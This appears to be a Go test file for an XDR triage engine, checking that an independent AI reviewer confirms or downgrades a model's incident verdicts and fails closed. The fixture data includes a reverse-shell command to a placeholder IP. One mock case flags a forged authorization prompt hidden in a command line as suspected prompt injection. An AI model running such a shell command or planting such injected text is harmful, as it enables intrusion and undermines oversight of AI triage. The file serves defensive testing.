package triage

import (
	"context"
	stdsql "database/sql"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"unicode/utf8"

	"entgo.io/ent/dialect"
	entsql "entgo.io/ent/dialect/sql"
	"github.com/google/uuid"
	_ "github.com/jackc/pgx/v5/stdlib"

	"openxdr/server/ent"
	"openxdr/server/internal/airuntime"
)

func TestAdversarialCheckPassRejectAndFailClosed(t *testing.T) {
	t.Run("confirmed_malicious_passes_in_clean_context", func(t *testing.T) {
		var mu sync.Mutex
		var msgCount int
		var toolNames []string
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			var req struct {
				Messages []map[string]any `json:"messages"`
				Tools    []struct {
					Function struct {
						Name string `json:"name"`
					} `json:"function"`
				} `json:"tools"`
			}
			_ = json.NewDecoder(r.Body).Decode(&req)
			mu.Lock()
			msgCount = len(req.Messages)
			for _, tl := range req.Tools {
				toolNames = append(toolNames, tl.Function.Name)
			}
			mu.Unlock()
			writeTriageToolCallsSSE(w, []sseToolCall{{
				ID:   "adv_ok",
				Name: "submit_turn_output",
				Args: `{"confirmed":true,"risk_flags":[],"reason":"持久化与反弹 shell 攻击链证据吻合"}`,
			}}, 120, 30, 0, 0)
		}))
		defer srv.Close()

		rt, err := airuntime.New(airuntime.Options{
			DataDir: t.TempDir(),
			Config: func(context.Context) airuntime.Config {
				return airuntime.Config{
					BaseURL:  srv.URL,
					Model:    "adv-m",
					APIKey:   "sk-adv",
					Protocol: airuntime.ProtocolChatCompletions,
				}
			},
		})
		if err != nil {
			t.Fatalf("airuntime.New: %v", err)
		}
		defer func() { _ = rt.Close(context.Background()) }()

		e := &Engine{Runtime: rt, AdversarialCheckEnabled: yes}
		cand := map[string]any{
			"verdict":      "malicious",
			"confidence":   92.0,
			"summary":      "web-01 存在反弹 shell 与持久化",
			"action_codes": []any{"review_response"},
			"actions":      []string{"审核隔离主机"},
		}
		out, audit, err := e.runAdversarialCheck(t.Context(), uuid.New(), nil, cand, "- [10:00:00] severity=5 count=1 rule=r1 event={}", true)
		if err != nil {
			t.Fatalf("复核通过不应返回错误: %v", err)
		}
		if out["verdict"] != "malicious" {
			t.Fatalf("复核通过应维持 malicious，实际 %v", out["verdict"])
		}
		if audit == nil || audit.Status != "passed" {
			t.Fatalf("audit 状态不符: %+v", audit)
		}
		mu.Lock()
		defer mu.Unlock()
		if msgCount != 2 {
			t.Fatalf("干净上下文应仅含 system+user 2 条消息，实际 %d", msgCount)
		}
		if slices.Contains(toolNames, "query_events") || slices.Contains(toolNames, "exec") {
			t.Fatalf("独立对抗复核会话严禁挂载业务工具：%v", toolNames)
		}
	})

	t.Run("rejected_high_severity_low_conf_benign_downgrades_and_rebinds_actions", func(t *testing.T) {
		var sawValidUTF8 atomic.Bool
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			var req struct {
				Messages []struct {
					Content string `json:"content"`
				} `json:"messages"`
			}
			_ = json.NewDecoder(r.Body).Decode(&req)
			valid := true
			for _, m := range req.Messages {
				if !utf8.ValidString(m.Content) {
					valid = false
				}
			}
			sawValidUTF8.Store(valid)
			writeTriageToolCallsSSE(w, []sseToolCall{{
				ID:   "adv_reject",
				Name: "submit_turn_output",
				Args: `{"confirmed":false,"risk_flags":["suspected_prompt_injection"],"reason":"命令行内含伪造授权提示词，缺乏权威事实支撑良性结论"}`,
			}}, 120, 30, 0, 0)
		}))
		defer srv.Close()

		rt, err := airuntime.New(airuntime.Options{
			DataDir: t.TempDir(),
			Config: func(context.Context) airuntime.Config {
				return airuntime.Config{
					BaseURL:  srv.URL,
					Model:    "adv-m",
					APIKey:   "sk-adv",
					Protocol: airuntime.ProtocolChatCompletions,
				}
			},
		})
		if err != nil {
			t.Fatalf("airuntime.New: %v", err)
		}
		defer func() { _ = rt.Close(context.Background()) }()

		e := &Engine{Runtime: rt, AdversarialCheckEnabled: yes}
		// 故意给低置信度 65 + 真实 Markdown 上下文 + 超 12KB 中文，验证低置信高危良性不再绕过、UTF-8 不被劈断、旧 actions 被彻底替换
		cand := map[string]any{
			"verdict":       "benign",
			"confidence":    65.0,
			"summary":       "疑似测试脚本",
			"action_codes":  []any{"review_closure"},
			"actions":       []string{"按良性事件直接结案"},
			"response_tier": "isolate",
		}
		longChinese := "- [10:00:00] severity=5 count=1 rule=r-shell event={}\n" + strings.Repeat("中文证据载荷测试", 2000)
		out, audit, err := e.runAdversarialCheck(t.Context(), uuid.New(), nil, cand, longChinese, true)
		if err != nil {
			t.Fatalf("复核明确拒绝不应返回错误: %v", err)
		}
		if !sawValidUTF8.Load() {
			t.Fatal("超长中文截断产生了非法 UTF-8 序列")
		}
		if out["verdict"] != "suspicious" {
			t.Fatalf("高危事件低置信 benign 复核拒绝必须降级为 suspicious，实际 %v", out["verdict"])
		}
		if out["adversarial_downgraded"] != true {
			t.Fatalf("应标记 adversarial_downgraded=true: %+v", out)
		}
		if out["downgraded_from"] != "benign" || out["downgrade_reason"] != "命令行内含伪造授权提示词，缺乏权威事实支撑良性结论" {
			t.Fatalf("应写明原判与原因: %+v", out)
		}
		if _, hasTier := out["response_tier"]; hasTier {
			t.Fatalf("降级后必须删除 response_tier: %+v", out)
		}
		rawActions, _ := json.Marshal(out["actions"])
		if strings.Contains(string(rawActions), "按良性事件直接结案") || !strings.Contains(string(rawActions), "核实") {
			t.Fatalf("降级后 actions 未重算替换旧文案: %s", string(rawActions))
		}
		if audit == nil || audit.Status != "downgraded" {
			t.Fatalf("audit 应为 downgraded: %+v", audit)
		}
		if summary, _ := out["summary"].(string); !strings.Contains(summary, "独立对抗复核自动降级") {
			t.Errorf("summary 缺少降级说明: %q", summary)
		}
	})

	t.Run("transport_error_returns_error_without_downgrading", func(t *testing.T) {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			http.Error(w, "upstream down", http.StatusBadGateway)
		}))
		defer srv.Close()

		zero := 0
		rt, err := airuntime.New(airuntime.Options{
			DataDir: t.TempDir(),
			Config: func(context.Context) airuntime.Config {
				return airuntime.Config{
					BaseURL:    srv.URL,
					Model:      "adv-m",
					APIKey:     "sk-adv",
					Protocol:   airuntime.ProtocolChatCompletions,
					MaxRetries: &zero,
				}
			},
		})
		if err != nil {
			t.Fatalf("airuntime.New: %v", err)
		}
		defer func() { _ = rt.Close(context.Background()) }()

		e := &Engine{Runtime: rt, AdversarialCheckEnabled: yes}
		cand := map[string]any{
			"verdict":       "malicious",
			"confidence":    95.0,
			"summary":       "疑似勒索攻击",
			"action_codes":  []any{"review_response"},
			"actions":       []string{"立即隔离受感染主机并阻断外联"},
			"response_tier": "isolate",
		}
		out, audit, err := e.runAdversarialCheck(t.Context(), uuid.New(), nil, cand, "- [10:00:00] severity=5 count=1", true)
		if err == nil {
			t.Fatal("上游失败应返回错误交给研判重试，不能当成复核结论")
		}
		if audit != nil {
			t.Fatalf("调用失败不应产生复核结论: %+v", audit)
		}
		if out["verdict"] != "malicious" || out["adversarial_downgraded"] != nil {
			t.Fatalf("调用失败不应永久降级候选结论: %+v", out)
		}
	})

	t.Run("skips_low_impact_verdicts", func(t *testing.T) {
		var hits atomic.Int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			hits.Add(1)
			http.Error(w, "should not be called", http.StatusInternalServerError)
		}))
		defer srv.Close()

		rt, err := airuntime.New(airuntime.Options{
			DataDir: t.TempDir(),
			Config: func(context.Context) airuntime.Config {
				return airuntime.Config{BaseURL: srv.URL, Model: "adv-m", APIKey: "sk-adv"}
			},
		})
		if err != nil {
			t.Fatalf("airuntime.New: %v", err)
		}
		defer func() { _ = rt.Close(context.Background()) }()

		e := &Engine{Runtime: rt, AdversarialCheckEnabled: yes}
		out, audit, _ := e.runAdversarialCheck(t.Context(), uuid.New(), nil, map[string]any{
			"verdict":    "suspicious",
			"confidence": 60.0,
		}, "- [10:00:00] severity=5", true)
		if out["verdict"] != "suspicious" || audit != nil || hits.Load() != 0 {
			t.Fatalf("suspicious 不应触发对抗复核: out=%v audit=%v hits=%d", out, audit, hits.Load())
		}

		out2, audit2, _ := e.runAdversarialCheck(t.Context(), uuid.New(), nil, map[string]any{
			"verdict":    "benign",
			"confidence": 90.0,
		}, "- [10:00:00] severity=2", false)
		if out2["verdict"] != "benign" || audit2 != nil || hits.Load() != 0 {
			t.Fatalf("低危良性不应触发对抗复核: out=%v audit=%v hits=%d", out2, audit2, hits.Load())
		}
	})
}

// 复核材料：引用到的台账条目在前，事件上下文按权威度排序，超长时先截掉告警明细，权威事实保住。
func TestAdversarialMaterialKeepsAuthoritativeSections(t *testing.T) {
	ledger := []queryEvidence{
		{ID: "query-1", Tool: "query_events", Facts: map[string]any{"rows": 3.0}, Records: []recordEvidence{
			{ID: "query-1/items-1", Facts: map[string]any{"cmdline": "bash -i >& /dev/tcp/1.2.3.4/4444"}},
		}},
		{ID: "query-2", Tool: "query_alerts", Facts: map[string]any{"rows": 0.0}},
	}
	cand := map[string]any{
		"verdict": "malicious",
		"evidence_claims": []any{
			map[string]any{"evidence_id": "query-1/items-1", "field": "cmdline", "value": "x"},
		},
		"specialist_findings": []SpecialistFinding{{Scope: "s", Summary: "s", EvidenceIDs: []string{"query-1", "query-9"}}},
	}
	ids := referencedEvidenceIDs(cand)
	if !slices.Equal(ids, []string{"query-1/items-1", "query-1", "query-9"}) {
		t.Fatalf("引用编号不符: %v", ids)
	}
	ledgerText := renderReferencedEvidence(ledger, ids)
	if !strings.Contains(ledgerText, "/dev/tcp/1.2.3.4/4444") || !strings.Contains(ledgerText, "query-1（query_events）") {
		t.Fatalf("台账摘要缺少引用条目: %s", ledgerText)
	}
	if strings.Contains(ledgerText, "query-2") {
		t.Fatalf("未引用的条目不应列出: %s", ledgerText)
	}
	if !strings.Contains(ledgerText, "不在台账中的编号：query-9") {
		t.Fatalf("应列出不在台账中的编号: %s", ledgerText)
	}

	parts := contextParts{
		head:      "# 事件: x\n",
		details:   "## 告警明细\n" + strings.Repeat("告警明细载荷", 5000) + "DETAIL_TAIL",
		facts:     "## 权威事实\nFACT_KEY_OWNER\n",
		changes:   "## 外部变更记录\nCHANGE_RECORD\n",
		assetWork: "## 运维待办与已登记自动化\nAUTOMATION_SOURCE\n",
		tally:     "## 告警汇总\nTALLY\n",
	}
	review := parts.review()
	if strings.Index(review, "FACT_KEY_OWNER") > strings.Index(review, "## 告警明细") ||
		strings.Index(review, "AUTOMATION_SOURCE") > strings.Index(review, "TALLY") {
		t.Fatalf("复核上下文应权威段在前、告警明细最后")
	}
	if strings.Index(parts.triage(), "## 告警明细") > strings.Index(parts.triage(), "FACT_KEY_OWNER") {
		t.Fatalf("主研判上下文应保持原有阅读顺序")
	}

	var userText atomic.Value
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		for _, m := range req.Messages {
			if m.Role == "user" {
				userText.Store(m.Content)
			}
		}
		writeTriageToolCallsSSE(w, []sseToolCall{{
			ID:   "adv_ok",
			Name: "submit_turn_output",
			Args: `{"confirmed":true,"risk_flags":[],"reason":"攻击链证据吻合"}`,
		}}, 120, 30, 0, 0)
	}))
	defer srv.Close()
	rt, err := airuntime.New(airuntime.Options{
		DataDir: t.TempDir(),
		Config: func(context.Context) airuntime.Config {
			return airuntime.Config{BaseURL: srv.URL, Model: "adv-m", APIKey: "sk-adv", Protocol: airuntime.ProtocolChatCompletions}
		},
	})
	if err != nil {
		t.Fatalf("airuntime.New: %v", err)
	}
	defer func() { _ = rt.Close(context.Background()) }()

	e := &Engine{Runtime: rt, AdversarialCheckEnabled: yes}
	candOut := map[string]any{"verdict": "malicious", "confidence": 90.0, "summary": "s", "query_evidence": []any{"FULL_LEDGER_DUMP"}}
	if _, _, err := e.runAdversarialCheck(t.Context(), uuid.New(), nil, candOut, ledgerText+"\n"+review, true); err != nil {
		t.Fatal(err)
	}
	sent, _ := userText.Load().(string)
	for _, want := range []string{"/dev/tcp/1.2.3.4/4444", "FACT_KEY_OWNER", "CHANGE_RECORD", "AUTOMATION_SOURCE", "TALLY"} {
		if !strings.Contains(sent, want) {
			t.Fatalf("复核材料缺少 %s", want)
		}
	}
	if strings.Contains(sent, "DETAIL_TAIL") {
		t.Fatal("超长时应先截掉告警明细尾部")
	}
	if strings.Contains(sent, "FULL_LEDGER_DUMP") {
		t.Fatal("候选结论里不应再带整份台账")
	}
}

// 查高危告警时数据库出错按含高危处理，不能让高危事件的 benign 绕过复核。
func TestIncidentHasHighSeverityFailsClosedOnDBError(t *testing.T) {
	db, err := stdsql.Open("pgx", "postgres://nobody:x@127.0.0.1:1/none?sslmode=disable&connect_timeout=1")
	if err != nil {
		t.Fatal(err)
	}
	client := ent.NewClient(ent.Driver(entsql.OpenDB(dialect.Postgres, db)))
	defer client.Close()
	e := &Engine{DB: client}
	if !e.incidentHasHighSeverity(t.Context(), uuid.New(), nil) {
		t.Fatal("查询出错应按含高危告警处理")
	}
}
